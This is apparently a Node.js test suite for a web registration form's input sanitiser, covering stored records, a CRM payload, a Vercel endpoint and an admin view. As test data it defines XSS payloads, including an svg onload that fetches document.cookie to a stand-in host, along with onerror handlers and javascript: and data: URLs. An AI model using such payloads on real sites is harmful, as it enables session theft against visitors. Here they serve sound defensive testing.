// /register input hygiene. A public form once stored a lead whose name, company, contact and notes held
// <svg onload=fetch(...)> and <img onerror=...>. Every answer is now stored as plain text (steps 1 and 2), cleaned again
// when the CRM payload is built (older records were kept as typed), names with markup or links are refused, only the
// form's own fields and choices are kept, and a visitor cannot ask for a CRM dry run.
const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('fs');
const path = require('path');
const vm = require('vm');
const Module = require('module');
const H = require('../src/lib/handlers');
const IC = require('../src/lib/input-clean');
const { buildPayload, COUNTRY_NAMES } = require('../src/lib/intake');
const { wrap } = require('../src/lib/adapter');
const { memStorage, mockCrm, env, req } = require('../support/helpers');

const repo = path.resolve(__dirname, '..', '..');
const ch = (...c) => String.fromCharCode(...c);
const NL = ch(10), CR = ch(13), TAB = ch(9);
// C0, DEL, C1 (NEL), line and paragraph separators, bidi overrides and isolates, zero-width marks, BOM
const INVISIBLE = [0, 7, 27, 127, 0x85, 0x9b, 0x2028, 0x2029, 0x202e, 0x202a, 0x2066, 0x2069, 0x200e, 0x200f, 0x061c, 0x200b, 0x200d, 0x2060, 0xfeff];
const XSS = '<svg onload=fetch("https://x.example/"+document.cookie)><img src=x onerror=alert(1)>';
const STEP1 = { ctype: 'company', name: 'Amira Haddad', email: 'amira@harbourline.example', cc: 'AE', dial: '+971', phone: '50 123 4567' };
const FULL = { ...STEP1, company: 'Harbourline Trading FZE', regCountry: 'United Arab Emirates', services: ['Pay suppliers directly'], monthly: '50k to 250k', message: 'We pay suppliers.' };
const ADMIN = { authorization: 'Bearer admin-key-123456' };
const setup = () => { const storage = memStorage(), crm = mockCrm(); return { storage, crm, deps: { storage, env: env(), fetch: crm.fetch } }; };
const records = (storage) => [...storage.m.keys()].filter((k) => k.startsWith('registrations/'));
// Every string anywhere in a value.
const strings = (v) => (typeof v === 'string' ? [v] : Array.isArray(v) ? v.flatMap(strings) : v && typeof v === 'object' ? Object.values(v).flatMap(strings) : []);
const noMarkup = (v, what) => {
  for (const s of strings(v)) {
    assert.doesNotMatch(s, /[<>]/, `${what}: ${JSON.stringify(s)}`);
    for (const c of INVISIBLE) assert.ok(!s.includes(ch(c)), `${what}: U+${c.toString(16)} in ${JSON.stringify(s)}`);
  }
};

// ---- the sanitiser ----
test('plainText / oneLine: tags, comments, control, C1, U+2028/2029, bidi and zero-width characters are removed', () => {
  assert.equal(IC.plainText('Ana ' + XSS + 'Ruiz', 200), 'Ana Ruiz');
  assert.equal(IC.plainText('<<script>script>alert(1)<</script>/script>', 200), 'alert(1)');
  assert.equal(IC.plainText('a<!-- x -->b<?php ?>c</p>d<x', 200), 'abcd');
  assert.equal(IC.plainText('volume < 5k and a<5', 200), 'volume < 5k and a<5', 'a "<" that opens no tag is honest text');
  assert.equal(IC.plainText('AT&T &lt;svg&gt;', 200), 'AT&T &lt;svg&gt;', 'entities are never decoded');
  const dirty = 'Ana' + INVISIBLE.map(ch).join('') + ' Ruiz';
  assert.equal(IC.oneLine(dirty, 200), 'Ana Ruiz');
  assert.equal(IC.oneLine('line one' + CR + NL + 'line two' + ch(0x2028) + 'three' + TAB + 'four', 200), 'line one line two three four');
  assert.equal(IC.plainText('para one' + NL + NL + NL + NL + 'para two', 200), 'para one' + NL + NL + 'para two');
  assert.equal(IC.oneLine('a > b < c', 200), 'a b c');
  for (const v of [null, undefined, {}, ['a', 'b'], () => 1, NaN]) assert.equal(IC.plainText(v, 50), '');
  assert.equal(IC.oneLine('x'.repeat(500), 10).length, 10);
});

test('nameProblem refuses markup, angle brackets, script and data: schemes and links; honest names pass', () => {
  for (const bad of [XSS, '<b>Ana</b>', 'Ana <', 'a > b', 'javascript:alert(1)', 'JavaScript :x', 'vbscript:x', 'data:text/html,<p>', 'data:image/png;base64,AA', 'https://evil.example', 'ftp://x',
    '<' + ch(0x200b) + 'svg onload=x>', 'Ana' + ch(0) + '<img src=x onerror=y>']) {
    assert.equal(IC.nameProblem(bad), true, bad);
  }
  for (const ok of ['Ana Ruiz', "O'Brien & Sons", 'AT&T Ltd', 'Big Data: Analytics Ltd', 'Harbourline Trading FZE', 'Zoë Müller-Lüdenscheidt', 'Studio 5:30', '']) {
    assert.equal(IC.nameProblem(ok), false, ok);
  }
});

test('emailOk is strict: no markup, quotes, spaces, double dots or a missing domain', () => {
  for (const bad of ['<svg/onload=x>@a.bc', 'a<b@x.co', 'a"b@x.co', 'a b@x.co', 'a..b@x.co', '.a@x.co', 'a.@x.co', 'a@b', 'a@b.c', 'a@-x.co', 'a@x.co<svg>', 'a@x.co)', 'javascript:x@a.co', '@x.co', 'a@@x.co', '']) {
    assert.equal(IC.emailOk(bad), false, bad);
  }
  for (const ok of ['ana@harbourline.example', "o'brien@x.co", 'first.last+tag@sub.example.co.uk', 'a_b-c%d@x-y.io']) assert.equal(IC.emailOk(ok), true, ok);
});

test('cleanWebsite keeps a domain or http(s) URL and blanks anything else', () => {
  assert.equal(IC.cleanWebsite('harbourline.example'), 'harbourline.example');
  assert.equal(IC.cleanWebsite('https://harbourline.example/about?x=1'), 'https://harbourline.example/about?x=1');
  for (const bad of ['javascript:alert(1)', 'data:text/html,x', 'x.example/"><svg onload=1>', 'not a site', 'http://', 'vbscript:x']) assert.equal(IC.cleanWebsite(bad), '', bad);
});

test('the server allow-lists match what the form offers: services, monthly and the country picker', () => {
  const html = fs.readFileSync(path.join(repo, 'register.html'), 'utf8');
  assert.deepEqual([...html.matchAll(/name="services" value="([^"]+)"/g)].map((m) => m[1]), IC.SERVICES);
  assert.deepEqual([...html.matchAll(/name="monthly" value="([^"]+)"/g)].map((m) => m[1]), IC.MONTHLY);
  // the picker is filled from register-phone.js plus "Another country" (register.js)
  assert.match(fs.readFileSync(path.join(repo, 'register.js'), 'utf8'), new RegExp(`other\\.value = '${IC.OTHER_COUNTRY}'`));
  assert.ok(COUNTRY_NAMES.includes('United Kingdom') && COUNTRY_NAMES.includes('United Arab Emirates'));
});

// ---- step 1 (Continue) ----
test('step 1: a name with markup or a link is refused with a plain message; nothing is stored', async () => {
  for (const name of [XSS, 'Ana <b>Ruiz</b>', 'https://x.example', 'javascript:alert(1)']) {
    const o = setup();
    const r = await H.save(req({ data: { ...STEP1, name }, step: 1, partial: true }), o.deps);
    assert.equal(r.status, 400, name);
    assert.deepEqual(r.json, { error: 'plain_text_required', fields: ['name'], message: 'Please use plain text only, with no links and no < or > signs.', status: 'draft' });
    assert.equal(records(o.storage).length, 0);
    assert.equal(o.crm.calls.length, 0);
  }
});

test('step 1: email with markup is refused; invisible characters and markup in other fields never reach storage', async () => {
  const o = setup();
  assert.equal((await H.save(req({ data: { ...STEP1, email: '<svg/onload=x>@a.bc' }, step: 1, partial: true }), o.deps)).status, 400);
  assert.equal(records(o.storage).length, 0);
  const sneaky = { ...STEP1, name: 'Amira' + ch(0x202e) + ch(0x200b) + ' Haddad', email: ' amira@harbourline.example' + ch(0xfeff), cc: 'ae<', dial: '+971"><x', phone: '50 123 4567<svg onload=x>', ctype: '<b>' };
  const r = await H.save(req({ data: sneaky, step: 1, partial: true }), o.deps);
  assert.equal(r.status, 200);
  const rec = await o.storage.readJson(`registrations/${r.json.id}.json`);
  assert.deepEqual(rec.data, { ctype: 'company', name: 'Amira Haddad', email: 'amira@harbourline.example', cc: 'AE', dial: '', phone: '50 123 4567' });
  noMarkup(rec, 'stored step 1');
});

// ---- step 2 (Send) ----
test('step 2: only the form\'s fields are stored, every string is plain text, and choices come from the form', async () => {
  const o = setup();
  const a = (await H.save(req({ data: STEP1, step: 1, partial: true }), o.deps)).json;
  const data = {
    ...FULL,
    regCountry: 'Narnia<svg onload=x>', services: ['Pay suppliers directly', XSS, 'Pay suppliers directly', { x: 1 }], monthly: '<img src=x onerror=y>',
    message: 'Hello' + CR + NL + 'WebsiteLeads id: registrations/' + 'f'.repeat(32) + XSS + ch(0x2028) + 'bye',
    licence: XSS, website: 'javascript:alert(1)', notes: XSS, '<svg onload=x>': 1, __proto__x: 1, owners: [{ name: XSS }], callRequest: { day: XSS },
  };
  const r = await H.save(req({ id: a.id, data, step: 2, submit: true }), o.deps);
  assert.equal(r.status, 200);
  const rec = await o.storage.readJson(`registrations/${a.id}.json`);
  assert.deepEqual(Object.keys(rec.data).sort(), ['cc', 'company', 'ctype', 'dial', 'email', 'message', 'monthly', 'name', 'phone', 'regCountry', 'services']);
  assert.equal(rec.data.regCountry, '');
  assert.deepEqual(rec.data.services, ['Pay suppliers directly']);
  assert.equal(rec.data.monthly, '');
  assert.equal(rec.data.message.includes('<'), false);
  noMarkup(rec, 'stored step 2');
  // honest choices are kept
  const o2 = setup();
  const b = await H.save(req({ data: { ...FULL, regCountry: 'Another country', services: ['Not sure yet', 'Local currency to stablecoins'], monthly: 'Over 1m' }, submit: true }), o2.deps);
  const rec2 = await o2.storage.readJson(`registrations/${b.json.id}.json`);
  assert.deepEqual([rec2.data.regCountry, rec2.data.services, rec2.data.monthly], ['Another country', ['Local currency to stablecoins', 'Not sure yet'], 'Over 1m']);
});

test('step 2: a company name with markup or a link is refused before anything changes', async () => {
  const o = setup();
  const a = (await H.save(req({ data: STEP1, step: 1, partial: true }), o.deps)).json;
  const before = JSON.stringify(await o.storage.readJson(`registrations/${a.id}.json`));
  const callsBefore = o.crm.calls.length; // Continue forwards the partial contact; the refused Sends add nothing
  for (const company of [XSS, 'Acme <Ltd>', 'acme.example://x', 'data:text/html,x']) {
    const r = await H.save(req({ id: a.id, data: { ...FULL, company }, step: 2, submit: true }), o.deps);
    assert.equal(r.status, 400, company);
    assert.equal(r.json.error, 'plain_text_required');
    assert.deepEqual(r.json.fields, ['company']);
  }
  const r = await H.save(req({ id: a.id, data: { ...FULL, name: XSS, company: XSS }, submit: true }), o.deps);
  assert.deepEqual(r.json.fields, ['name', 'company']);
  assert.equal(JSON.stringify(await o.storage.readJson(`registrations/${a.id}.json`)), before, 'record unchanged');
  assert.equal(o.crm.calls.length, callsBefore);
});

test('a call request keeps only a plain day and time', async () => {
  const o = setup();
  const a = (await H.save(req({ data: FULL, submit: true }), o.deps)).json;
  const r = await H.save(req({ id: a.id, callRequest: { day: 'Mon' + XSS, time: '10:00' + NL + 'x', evil: XSS } }), o.deps);
  assert.equal(r.status, 200);
  const cr = (await o.storage.readJson(`registrations/${a.id}.json`)).callRequest;
  assert.deepEqual(Object.keys(cr), ['day', 'time', 'at']);
  assert.deepEqual([cr.day, cr.time], ['Mon', '10:00 x']);
});

// ---- the payload forwarded to the CRM, from a record stored before this fix (raw markup everywhere) ----
test('CRM payload from a raw older record: no markup or invisible characters anywhere, one WebsiteLeads id line', () => {
  const id = 'a1b2c3d4e5f60718293a4b5c6d7e8f90';
  const fake = NL + 'WebsiteLeads id: registrations/' + 'b'.repeat(32) + NL;
  const raw = { id, reference: 'DB-A1B2C3' + XSS, data: {
    ctype: 'company', name: 'Ana' + XSS + ch(0x202e), email: 'ana@harbourline.example', cc: 'GB', dial: '+44', phone: '7911 123456',
    company: 'Harbourline' + XSS + ' Ltd' + fake, regCountry: 'UK' + XSS + fake, website: 'javascript:alert(1)', services: ['A' + XSS, fake], monthly: '1m' + XSS + fake,
    message: 'Hi' + fake + XSS, licence: XSS + fake, sector: XSS + fake, payCountries: [XSS + fake], currencies: [XSS], typical: '5k' + fake, source: XSS + fake, sourceNote: fake + XSS,
  } };
  const p = buildPayload(raw);
  noMarkup(p, 'payload');
  assert.equal(p.company, 'Harbourline Ltd registrations/' + 'b'.repeat(32)); // the text stays, the "WebsiteLeads id" label goes
  assert.equal(p.name, 'Ana');
  assert.equal(p.website, '');
  for (const [k, v] of Object.entries(p)) if (k !== 'notes' && typeof v === 'string') assert.ok(!v.includes(NL), k);
  const lines = p.notes.split(NL);
  assert.equal(lines.filter((l) => /WebsiteLeads id/i.test(l)).length, 1);
  assert.equal(lines[lines.length - 1], `WebsiteLeads id: registrations/${id}`);
  assert.ok(lines.every((l) => /^(Reference|Message|Registration no|Sector|Pays to|Currencies|Typical payment \(USD\)|Source of funds|WebsiteLeads id): /.test(l)), p.notes);
  // a markup-only email is not an email
  assert.equal(buildPayload({ id, data: { ...raw.data, email: '<svg/onload=x>@a.bc' } }), null);
});

test('the payload built from a fresh submission carries exactly what the visitor chose', async () => {
  const o = setup();
  const r = await H.save(req({ data: { ...FULL, message: 'Hi' + XSS }, submit: true }), o.deps);
  assert.equal(r.status, 200);
  const body = o.crm.calls[0].body;
  noMarkup(body, 'forwarded');
  assert.deepEqual([body.company, body.country, body.services, body.volume], ['Harbourline Trading FZE', 'United Arab Emirates', ['Pay suppliers directly'], '50k to 250k']);
  assert.match(body.notes, /^Reference: DB-[A-F0-9]{6}\nMessage: Hi\nWebsiteLeads id: registrations\/[a-f0-9]{32}$/);
});

test('register.js: names with markup or links are flagged before sending, and a plain_text_required answer names the fields', () => {
  const Form = require('../../register.js');
  const PLAIN = 'Use plain text only, with no links and no < or > signs';
  assert.deepEqual(Form.validate(FULL), {});
  assert.deepEqual(Form.validate({ ...FULL, name: XSS, company: 'https://x.example' }), { name: PLAIN, company: PLAIN });
  assert.deepEqual(Form.validateContact({ ...STEP1, name: 'javascript:alert(1)' }), { name: PLAIN });
  assert.deepEqual(Form.validate({ ...FULL, ctype: 'individual', company: XSS }), {}, 'an individual has no company field');
  assert.deepEqual(Form.validate({ ...FULL, company: 'Big Data: Analytics Ltd', name: "Ana O'Brien" }), {});
  // every case the page flags is one the API refuses, and the other way round
  for (const v of [XSS, 'a > b', 'data:text/html,x', 'ftp://x', 'Ana Ruiz', 'AT&T Ltd', 'Studio 5:30']) assert.equal(!!Form.validate({ ...FULL, company: v }).company, IC.nameProblem(v), v);
  assert.deepEqual(Form.outcome(400, { error: 'plain_text_required', fields: ['company'] }), { kind: 'fields', fields: ['company'], plain: true });
  assert.deepEqual(Form.contactOutcome(400, { error: 'plain_text_required', fields: ['name'] }), { kind: 'fields', fields: ['name'], plain: true });
});

// ---- dry run ----
test('a visitor\'s X-Vault-Dry-Run on Send is ignored: the CRM gets no dry-run header and the delivery is real', async () => {
  const o = setup();
  const r = await H.save(req({ data: FULL, submit: true }, { 'x-vault-dry-run': '1' }), o.deps);
  assert.equal(r.status, 200);
  assert.equal(o.crm.calls[0].headers['X-Vault-Dry-Run'], undefined);
  assert.equal((await o.storage.readJson(`registrations/${r.json.id}.json`)).intake.ok, true);
  const t = setup();
  await H.save(req({ data: FULL, submit: true }, { 'x-vault-dry-run': '1', ...ADMIN }), t.deps);
  assert.equal(t.crm.calls[0].headers['X-Vault-Dry-Run'], '1');
});

test('JSON answers are sent with nosniff', async () => {
  const fn = wrap(async () => ({ status: 200, json: { ok: true } }));
  const r = await fn({ method: 'GET', url: 'http://x/api/load', headers: new Map() });
  assert.equal(r.headers['X-Content-Type-Options'], 'nosniff');
  assert.equal(r.headers['Content-Type'], 'application/json; charset=utf-8');
});

// ---- the Vercel api/save.js (the live site) cleans the same way ----
function vercel() {
  const m = new Map();
  const blob = {
    put: async (p, body) => { m.set(p, String(body)); },
    get: async (p) => (m.has(p) ? { stream: new Response(m.get(p)).body } : null),
    list: async () => ({ blobs: [...m.keys()].map((pathname) => ({ pathname })), hasMore: false }),
  };
  const load = Module._load;
  Module._load = function (request, ...rest) { return request === '@vercel/blob' ? blob : load.call(this, request, ...rest); };
  try {
    for (const f of ['_lib.js', 'save.js']) delete require.cache[path.join(repo, 'api', f)];
    return { m, save: require(path.join(repo, 'api', 'save.js')) };
  } finally { Module._load = load; }
}
async function callVercel(handler, body) {
  const res = { headers: {}, statusCode: 0, setHeader(k, v) { this.headers[k] = v; }, end(b) { this.body = JSON.parse(b); } };
  await handler({ method: 'POST', headers: {}, body }, res);
  return res;
}

test('Vercel api/save.js: refuses names with markup, strict email, stores only the form fields as plain text', async (t) => {
  const prev = process.env.BLOB_READ_WRITE_TOKEN;
  process.env.BLOB_READ_WRITE_TOKEN = 'test';
  t.after(() => { if (prev === undefined) delete process.env.BLOB_READ_WRITE_TOKEN; else process.env.BLOB_READ_WRITE_TOKEN = prev; });
  const v = vercel();
  const bad = await callVercel(v.save, { data: { ...FULL, name: XSS } });
  assert.equal(bad.statusCode, 400);
  assert.deepEqual(bad.body.fields, ['name']);
  assert.equal(bad.body.error, 'plain_text_required');
  assert.equal(bad.headers['X-Content-Type-Options'], 'nosniff');
  assert.equal((await callVercel(v.save, { data: { ...FULL, email: '<svg/onload=x>@a.bc' } })).statusCode, 400);
  assert.equal(v.m.size, 0);
  const ok = await callVercel(v.save, { data: { ...FULL, message: 'Hi' + XSS, licence: XSS, regCountry: 'Narnia', services: [XSS, 'Not sure yet'] }, step: 2 });
  assert.equal(ok.statusCode, 200);
  const rec = JSON.parse(v.m.get(`registrations/${ok.body.id}.json`));
  assert.deepEqual(Object.keys(rec.data).sort(), ['cc', 'company', 'ctype', 'dial', 'email', 'message', 'monthly', 'name', 'phone', 'regCountry', 'services']);
  assert.deepEqual([rec.data.message, rec.data.regCountry, rec.data.services], ['Hi', '', ['Not sure yet']]);
  noMarkup(rec, 'vercel stored');
  await callVercel(v.save, { id: ok.body.id, submit: true });
  const cr = await callVercel(v.save, { id: ok.body.id, callRequest: { day: XSS + 'Tue', time: '9' } });
  assert.equal(cr.statusCode, 200);
  assert.equal(JSON.parse(v.m.get(`registrations/${ok.body.id}.json`)).callRequest.day, 'Tue');
});

// ---- the team page renders stored records (not cleaned before this fix) as text ----
test('admin.js: markup in every field of a stored record renders as text, in the list and the detail view', async () => {
  const P = '"><svg onload=alert(1)><img src=x onerror=alert(2)>\'`';
  const arr = [P, P];
  const record = {
    id: P, reference: P, status: 'submitted', submittedAt: P, updatedAt: P, step: P,
    callRequest: { day: P, time: P },
    files: [{ kind: P, name: P }],
    data: { name: P, email: P, dial: P, phone: P, reach: P, company: P, regCountry: P, licence: P, legal: P, sector: P, website: P, addr1: P, area: P, city: P, pobox: P, addrCountry: P,
      services: arr, coins: arr, networks: arr, payCountries: arr, currencies: arr, payee: P, typical: P, monthly: P, freq: P, source: P, sourceNote: P,
      owners: [{ name: P, role: P, pct: P }], pep: P, declare: P },
  };
  const items = [
    { id: P, reference: P, status: 'draft', step: P, updatedAt: P, name: P, email: P, phone: P, company: P, files: P, call: true, partial: false },
    { id: P, reference: P, status: 'draft', step: 2, updatedAt: P, name: P, email: P, phone: P, company: P, files: P, call: false, partial: true },
  ];
  const html = [];
  const node = () => ({
    _h: '', handlers: {}, attrs: {}, hidden: false,
    set innerHTML(v) { this._h = v; html.push(v); }, get innerHTML() { return this._h; },
    addEventListener(t, f) { this.handlers[t] = f; }, setAttribute(k, v) { this.attrs[k] = v; }, getAttribute(k) { return this.attrs[k]; },
    querySelector() { return { addEventListener() {}, value: '' }; },
  });
  const adm = node(), out = node();
  const fetch = async (url, init) => {
    const b = JSON.parse(init.body);
    return { ok: true, status: 200, json: async () => (b.action === 'list' ? { ok: true, items } : { ok: true, record }) };
  };
  const ctx = vm.createContext({
    document: { getElementById: (id) => (id === 'adm' ? adm : id === 'out' ? out : null) },
    sessionStorage: { getItem: () => 'admin-key-123456', setItem() {}, removeItem() {} },
    fetch, Date, setTimeout, Promise, JSON, String, Array, Object,
  });
  vm.runInContext(fs.readFileSync(path.join(repo, 'admin.js'), 'utf8'), ctx);
  const settle = () => new Promise((r) => setImmediate(r));
  await settle(); await settle();
  adm.handlers.click({ target: { closest: (sel) => (sel === 'tr[data-id]' ? { getAttribute: () => P } : null) } });
  await settle(); await settle();
  const list = html.find((h) => h.includes('<table>'));
  const detail = html.find((h) => h.includes('<div class="det">'));
  assert.ok(list && detail, 'both views rendered');
  const TAGS = new Set(['div', 'h2', 'h4', 'span', 'table', 'thead', 'tbody', 'tr', 'th', 'td', 'br', 'button', 'dl', 'dt', 'dd', 'p']);
  const ATTRS = new Set(['class', 'data-id', 'data-back', 'data-file', 'data-name', 'style']);
  for (const h of [list, detail]) {
    assert.doesNotMatch(h, /<svg|<img|<script/i);
    for (const m of h.matchAll(/<\/?([a-zA-Z0-9]+)([^>]*)>/g)) {
      assert.ok(TAGS.has(m[1].toLowerCase()), `unexpected tag <${m[1]}>`);
      const rest = m[2].replace(/\s([a-z-]+)(?:="([^"<>]*)")?/g, (all, name) => { assert.ok(ATTRS.has(name), `unexpected attribute ${name}`); return ''; });
      assert.equal(rest.trim().replace(/^\/$/, ''), '', `stray text inside <${m[1]}${m[2]}>`);
    }
    assert.ok(h.includes('&quot;&gt;&lt;svg onload=alert(1)&gt;&lt;img src=x onerror=alert(2)&gt;&#39;`'), 'the value is shown as text');
  }
  assert.match(list, /<tr data-id="&quot;&gt;&lt;svg onload=alert\(1\)/);
});
